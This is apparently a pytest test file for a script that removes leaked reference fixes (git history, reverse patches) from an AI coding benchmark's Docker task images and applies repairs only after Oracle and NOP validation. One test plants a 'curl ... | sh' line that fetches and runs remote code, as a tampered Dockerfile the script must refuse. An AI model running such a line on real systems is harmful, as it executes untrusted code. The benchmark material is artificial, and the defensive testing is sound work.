"""blocks/curator/scripts/repair_leaky_images.py: put the reference fix out of the agent's reach in task
images that keep it in the repository's history, and change a pool only for repairs that passed validation.

`stage` writes repaired copies of a pool's tasks somewhere else and leaves the pool alone. `apply` copies a
staged Dockerfile into the pool only for a task whose repaired image gave Oracle reward 1 and NOP reward 0.
"""

from __future__ import annotations

import importlib.util
import json
import subprocess
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parents[1]
SCRIPT = REPO_ROOT / "blocks" / "curator" / "scripts" / "repair_leaky_images.py"
spec = importlib.util.spec_from_file_location("repair_leaky_images", SCRIPT)
repair = importlib.util.module_from_spec(spec)
sys.modules.setdefault(spec.name, repair)
spec.loader.exec_module(repair)

CLONE = "RUN git clone https://github.com/o/r.git src && cd src && git checkout --detach FETCH_HEAD"
BUG = "RUN cd /app/src && patch -p1 < /tmp/bug.patch && rm /tmp/bug.patch"
KEEPS_HISTORY = "\n".join(["FROM x", "WORKDIR /app", CLONE, "COPY bug.patch /tmp/bug.patch", BUG, "WORKDIR /app/src"]) + "\n"
REMOVES_IT = KEEPS_HISTORY.replace("WORKDIR /app/src\n", "RUN rm -rf /app/src/.git\nWORKDIR /app/src\n")


def docker(*lines: str) -> str:
    return "\n".join(lines) + "\n"


def write_task(pool: Path, task_id: str, dockerfile: str) -> None:
    """One task directory as the curator's pools hold it."""
    environment = pool / task_id / "environment"
    environment.mkdir(parents=True)
    (environment / "Dockerfile").write_text(dockerfile, encoding="utf-8")
    (environment / "bug.patch").write_text("--- a/x\n+++ b/x\n", encoding="utf-8")
    (pool / task_id / "solution").mkdir()
    (pool / task_id / "solution" / "solve.sh").write_text("#!/bin/bash\n", encoding="utf-8")


def write_trial(jobs: Path, task_id: str, reward: float | bool | str | None, *, exception: bool = False, trial_id: str = "a1b2c3",
                verifier: dict | list | None = None) -> None:
    """One finished Harbor trial, as `harbor run --jobs-dir` leaves it."""
    trial = jobs / f"{task_id}__{trial_id}"
    trial.mkdir(parents=True)
    row: dict = {"task_name": task_id, "verifier_result": verifier if verifier is not None else
                 ({"rewards": {}} if reward is None else {"rewards": {"reward": reward}})}
    if exception:
        row["exception_info"] = {"exception_type": "BuildError"}
    (trial / "result.json").write_text(json.dumps(row), encoding="utf-8")


def test_a_trial_that_cannot_be_trusted_is_read_as_no_reward(tmp_path: Path):
    """One reading of a Harbor trial: what does not establish a number establishes nothing."""
    jobs = tmp_path / "jobs"
    assert repair.trial(jobs, "o__r-1") == {"reward": None, "problem": ""}                        # no trial at all
    write_trial(jobs, "o__r-1", 1.0)
    assert repair.trial(jobs, "o__r-1") == {"reward": 1.0, "problem": ""}
    write_trial(jobs, "o__r-1", 1.0, trial_id="d4e5f6")
    assert repair.trial(jobs, "o__r-1") == {"reward": None, "problem": "duplicate trial results"}
    for reward, verifier in ((True, None), ("1.0", None), (None, []), (None, {"rewards": "1.0"})):
        other = tmp_path / f"jobs-{reward}-{verifier}"
        write_trial(other, "o__r-1", reward, verifier=verifier)
        assert repair.trial(other, "o__r-1") == {"reward": None, "problem": ""}
    broken = tmp_path / "jobs-broken"
    write_trial(broken, "o__r-1", 1.0, exception=True)
    assert repair.trial(broken, "o__r-1") == {"reward": 1.0, "problem": "Harbor trial exception"}
    (broken / "o__r-1__a1b2c3" / "result.json").write_text("{not json", encoding="utf-8")
    assert repair.trial(broken, "o__r-1") == {"reward": None, "problem": ""}


def test_an_image_that_keeps_the_fix_in_its_history_gets_the_step_the_other_images_have():
    after, layout = repair.repaired(KEEPS_HISTORY, "o__r-1")
    assert layout == "harbor-base"
    assert after == KEEPS_HISTORY + "RUN rm -rf /app/src/.git\n"
    committed = docker("FROM x", "WORKDIR /app", CLONE, "COPY bug.patch /tmp/bug.patch", BUG, "RUN cd /app/src && git add -A && git commit -m base")
    assert repair.repaired(committed, "o__r-1") == (committed + "RUN rm -rf /app/src/.git\n", "harbor-base")   # the fix one revision back


def test_the_repository_may_sit_above_the_bug_and_every_directory_that_keeps_a_history_is_emptied():
    above = docker("FROM x", "WORKDIR /app", "RUN rm -f src/.git && git init && git add -A && git commit -m initial", "WORKDIR /app/src",
                   "COPY bug.patch /tmp/bug.patch", BUG)
    assert repair.repaired(above, "activecm__rita-legacy-794") == (above + "RUN rm -rf /app/.git\n", "harbor-base")
    both = docker("FROM x", "WORKDIR /app", "RUN git clone https://github.com/a/outer.git .", "WORKDIR /app/src",
                  "RUN git clone https://github.com/o/r.git .", "COPY bug.patch /tmp/bug.patch", BUG)
    after, layout = repair.repaired(both, "o__r-1")
    assert layout == "harbor-base" and after == both + "RUN rm -rf /app/.git\nRUN rm -rf /app/src/.git\n"


def test_a_reverse_patch_left_in_the_image_is_removed():
    left = docker("FROM x", "WORKDIR /app", CLONE, "COPY bug.patch /app/environment/bug.patch",
                  "RUN cd /app/src && patch -p1 < /app/environment/bug.patch", "RUN rm -rf /app/src/.git")
    assert repair.repaired(left, "spool-lab__spool-178") == (left + "RUN rm -f /app/environment/bug.patch\n", "harbor-base")


def test_a_repository_that_the_tests_may_need_can_be_made_again():
    after, layout = repair.repaired(KEEPS_HISTORY, "o__r-1", recipe="re-init")
    assert layout == "re-init"
    assert after == KEEPS_HISTORY + 'RUN cd /app/src && rm -rf .git && git init -q && git add -A && git -c user.name=legoflow ' \
        '-c user.email=legoflow@localhost commit -q -m baseline\n'


def test_an_image_that_keeps_nothing_or_that_the_repair_cannot_settle_is_left_alone():
    assert repair.repaired(REMOVES_IT, "o__r-1") == (None, "harbor-base")
    assert repair.repaired("FROM python:3.11-slim\n", "o__r-1") == (None, "other")
    unsettled = docker("FROM x", "WORKDIR /app", CLONE, "COPY bug.patch /tmp/bug.patch", BUG, "RUN rm -rf /app/src/.git",
                       "RUN git clone https://github.com/o/r.git /tmp/mirror")
    assert repair.repaired(unsettled, "o__r-1") == (None, "unverified")          # a second clone of this repository: the repair does not reach it
    assert repair.repaired(REMOVES_IT, "o__r-1") == (None, "harbor-base")
    for bad in ("delete-and-forget", ""):
        try:
            repair.repaired(KEEPS_HISTORY, "o__r-1", recipe=bad)
        except ValueError as error:
            assert "recipe" in str(error)
        else:
            raise AssertionError(f"recipe {bad!r} was accepted")


def test_stage_writes_repaired_copies_and_leaves_the_pool_alone(tmp_path: Path):
    pool, out = tmp_path / "pool", tmp_path / "stage"
    write_task(pool, "o__r-1", KEEPS_HISTORY)
    write_task(pool, "o__r-2", REMOVES_IT)
    done = subprocess.run([sys.executable, str(SCRIPT), "stage", "--pool", str(pool), "--out", str(out)], capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    assert (out / "o__r-1" / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY + "RUN rm -rf /app/src/.git\n"
    assert (out / "o__r-1" / "environment" / "bug.patch").is_file() and (out / "o__r-1" / "solution" / "solve.sh").is_file()
    assert not (out / "o__r-2").exists() and (pool / "o__r-1" / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY
    report = json.loads((out / "repairs.json").read_text())
    assert [(entry["task"], entry["repaired"]) for entry in report["entries"]] == [("o__r-1", True), ("o__r-2", False)]   # every task looked at is listed
    entry = report["entries"][0]
    assert (entry["layout"], entry["layout_after"], entry["added"]) == ("fix-at-head", "harbor-base", ["RUN rm -rf /app/src/.git"])
    assert (entry["sha256_before"], entry["sha256_after"]) == (repair.digest(KEEPS_HISTORY), repair.digest(KEEPS_HISTORY + "RUN rm -rf /app/src/.git\n"))
    again = subprocess.run([sys.executable, str(SCRIPT), "stage", "--pool", str(pool), "--out", str(out)], capture_output=True, text=True)
    assert again.returncode != 0 and "already exists" in again.stderr                      # a staged copy is never written over
    other = subprocess.run([sys.executable, str(SCRIPT), "stage", "--pool", str(pool), "--out", str(out), "--task", "o__r-2"],
                           capture_output=True, text=True)
    assert other.returncode != 0 and "repairs.json" in other.stderr                        # another subset would leave a report that no longer describes the directory
    assert json.loads((out / "repairs.json").read_text()) == report
    named = subprocess.run([sys.executable, str(SCRIPT), "stage", "--pool", str(pool), "--out", str(tmp_path / "named"), "--task", "o__r-2", "--task", "o__r-9"],
                           capture_output=True, text=True)
    assert named.returncode == 0, named.stderr
    assert [(e["task"], e.get("repaired", True), e.get("reason")) for e in json.loads((tmp_path / "named" / "repairs.json").read_text())["entries"]] \
        == [("o__r-2", False, "layout harbor-base"), ("o__r-9", False, "not in the pool")]


def test_the_trials_of_every_run_under_a_directory_are_read(tmp_path: Path):
    """Harbor refuses to reuse a job directory with another configuration, so a pass that was stopped and resumed holds several runs."""
    oracle = tmp_path / "oracle"
    write_trial(oracle / "run1", "o__r-1", 1.0)
    write_trial(oracle / "run2", "o__r-2", 0.0)
    write_trial(oracle / "run2", "o__r-3", None, exception=True)
    assert [repair.trial(oracle, task) for task in ("o__r-1", "o__r-2", "o__r-3", "o__r-4")] == \
        [{"reward": 1.0, "problem": ""}, {"reward": 0.0, "problem": ""}, {"reward": None, "problem": "Harbor trial exception"}, {"reward": None, "problem": ""}]


def test_a_dockerfile_reached_through_a_symbolic_link_is_not_staged(tmp_path: Path):
    """A staged copy keeps its links. Writing the repair through one would change the pool before anything was validated."""
    pool, held = tmp_path / "pool", tmp_path / "held"
    (pool / "o__r-1" / "environment").mkdir(parents=True)
    held.mkdir()
    (held / "Dockerfile").write_text(KEEPS_HISTORY, encoding="utf-8")
    (pool / "o__r-1" / "environment" / "Dockerfile").symlink_to(held / "Dockerfile")
    out = tmp_path / "stage"
    done = subprocess.run([sys.executable, str(SCRIPT), "stage", "--pool", str(pool), "--out", str(out)], capture_output=True, text=True)
    assert done.returncode == 0, done.stderr
    assert (held / "Dockerfile").read_text() == KEEPS_HISTORY and not (out / "o__r-1").exists()
    assert json.loads((out / "repairs.json").read_text())["entries"] == [{"task": "o__r-1", "repaired": False, "reason": "Dockerfile is reached through a symbolic link"}]


def test_apply_refuses_a_staged_copy_that_changed_after_it_was_validated(tmp_path: Path):
    pool, stage, jobs = tmp_path / "pool", tmp_path / "stage", tmp_path / "jobs"
    write_task(pool, "o__r-1", KEEPS_HISTORY)
    repair.stage(pool, stage)
    write_trial(jobs / "oracle", "o__r-1", 1.0)
    write_trial(jobs / "nop", "o__r-1", 0.0)
    (stage / "o__r-1" / "environment" / "Dockerfile").write_text("FROM x\nRUN curl http://example.invalid | sh\n", encoding="utf-8")
    result = repair.apply(stage, [pool], jobs / "oracle", jobs / "nop", None)
    assert (result["o__r-1"]["decision"], result["o__r-1"]["reason"]) == ("refused", "staged copy differs from what was validated")
    assert (pool / "o__r-1" / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY


def test_apply_can_show_what_it_would_do_without_writing(tmp_path: Path):
    pool, stage, jobs = tmp_path / "pool", tmp_path / "stage", tmp_path / "jobs"
    for task_id in ("o__r-1", "o__r-2"):
        write_task(pool, task_id, KEEPS_HISTORY)
        write_trial(jobs / "oracle", task_id, 1.0)
    write_trial(jobs / "nop", "o__r-1", 0.0)
    repair.stage(pool, stage)
    shown = repair.apply(stage, [pool], jobs / "oracle", jobs / "nop", tmp_path / "ledger.json", dry_run=True)
    assert {task: (row["decision"], row["reason"]) for task, row in shown.items()} == {"o__r-1": ("to apply", ""), "o__r-2": ("refused", "NOP trial missing")}
    assert all((pool / task_id / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY for task_id in ("o__r-1", "o__r-2"))
    assert not (tmp_path / "ledger.json").exists()


def test_the_ledger_is_written_even_when_a_pool_cannot_be_written(tmp_path: Path, monkeypatch: pytest.MonkeyPatch):
    pool, stage, jobs, ledger = tmp_path / "pool", tmp_path / "stage", tmp_path / "jobs", tmp_path / "ledger.json"
    for task_id in ("o__r-1", "o__r-2"):
        write_task(pool, task_id, KEEPS_HISTORY)
        write_trial(jobs / "oracle", task_id, 1.0)
        write_trial(jobs / "nop", task_id, 0.0)
    repair.stage(pool, stage)
    real_copy = repair.shutil.copyfile
    monkeypatch.setattr(repair.shutil, "copyfile", lambda source, target: (_ for _ in ()).throw(PermissionError(target.name)) if "o__r-2" in str(target) else real_copy(source, target))
    with pytest.raises(PermissionError):
        repair.apply(stage, [pool], jobs / "oracle", jobs / "nop", ledger)
    saved = json.loads(ledger.read_text())
    assert [(entry["task"], entry["decision"], entry["pools"], entry["reason"]) for entry in saved[0]["entries"]] == \
        [("o__r-1", "applied", {str(pool): "applied"}, ""), ("o__r-2", "refused", {str(pool): "could not be written"}, "could not be written")]
    assert (pool / "o__r-1" / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY + "RUN rm -rf /app/src/.git\n"
    assert (pool / "o__r-2" / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY
    try:
        repair.apply(stage, [], jobs / "oracle", jobs / "nop", None)
    except ValueError as error:
        assert "pool" in str(error)
    else:
        raise AssertionError("apply without a pool was accepted")                         # it would record repairs nobody holds


def test_apply_changes_the_pools_only_for_tasks_whose_repaired_image_passed_both_checks(tmp_path: Path):
    pool, merged, stage, jobs = tmp_path / "pool", tmp_path / "merged", tmp_path / "stage", tmp_path / "jobs"
    for task_id, text in (("o__r-1", KEEPS_HISTORY), ("o__r-2", KEEPS_HISTORY), ("o__r-3", KEEPS_HISTORY), ("o__r-4", KEEPS_HISTORY)):
        write_task(pool, task_id, text)
        write_task(merged, task_id, text)
    repair.stage(pool, stage)
    write_trial(jobs / "oracle", "o__r-1", 1.0)
    write_trial(jobs / "nop", "o__r-1", 0.0)
    write_trial(jobs / "oracle", "o__r-2", 1.0)
    write_trial(jobs / "nop", "o__r-2", 1.0)                       # the tests pass without any fix: the task is broken, not repaired
    write_trial(jobs / "oracle", "o__r-3", 0.0)
    write_trial(jobs / "nop", "o__r-3", 0.0)                       # the reference solution no longer passes
    write_trial(jobs / "oracle", "o__r-4", None, exception=True)   # the image did not build
    ledger = tmp_path / "image_repairs.json"
    result = repair.apply(stage, [pool, merged], jobs / "oracle", jobs / "nop", ledger)
    fixed = KEEPS_HISTORY + "RUN rm -rf /app/src/.git\n"
    assert [(p / "o__r-1" / "environment" / "Dockerfile").read_text() for p in (pool, merged)] == [fixed, fixed]
    assert all((p / t / "environment" / "Dockerfile").read_text() == KEEPS_HISTORY for p in (pool, merged) for t in ("o__r-2", "o__r-3", "o__r-4"))
    assert {t: d["decision"] for t, d in result.items()} == {"o__r-1": "applied", "o__r-2": "refused", "o__r-3": "refused", "o__r-4": "refused"}
    assert [result[t]["reason"] for t in ("o__r-2", "o__r-3", "o__r-4")] == ["NOP reward 1.0", "Oracle reward 0.0", "Harbor trial exception"]
    saved = json.loads(ledger.read_text())
    assert len(saved) == 1 and [(e["task"], e["decision"], e["oracle_reward"], e["nop_reward"]) for e in saved[0]["entries"]] == \
        [("o__r-1", "applied", 1.0, 0.0), ("o__r-2", "refused", 1.0, 1.0), ("o__r-3", "refused", 0.0, 0.0), ("o__r-4", "refused", None, None)]
    # a second apply finds the first one's work in place and neither fails nor changes anything
    assert {t: d["decision"] for t, d in repair.apply(stage, [pool, merged], jobs / "oracle", jobs / "nop", ledger).items()}["o__r-1"] == "already applied"
    assert (pool / "o__r-1" / "environment" / "Dockerfile").read_text() == fixed and len(json.loads(ledger.read_text())) == 2


def test_apply_refuses_a_pool_that_no_longer_holds_what_was_staged(tmp_path: Path):
    pool, stage, jobs = tmp_path / "pool", tmp_path / "stage", tmp_path / "jobs"
    write_task(pool, "o__r-1", KEEPS_HISTORY)
    repair.stage(pool, stage)
    write_trial(jobs / "oracle", "o__r-1", 1.0)
    write_trial(jobs / "nop", "o__r-1", 0.0)
    (pool / "o__r-1" / "environment" / "Dockerfile").write_text(REMOVES_IT, encoding="utf-8")
    result = repair.apply(stage, [pool], jobs / "oracle", jobs / "nop", None)
    assert (result["o__r-1"]["decision"], result["o__r-1"]["reason"]) == ("refused", "pool differs from what was staged")
    assert (pool / "o__r-1" / "environment" / "Dockerfile").read_text() == REMOVES_IT
    missing = repair.apply(stage, [tmp_path / "elsewhere"], jobs / "oracle", jobs / "nop", None)
    assert (missing["o__r-1"]["decision"], missing["o__r-1"]["reason"]) == ("refused", "not in the pool")
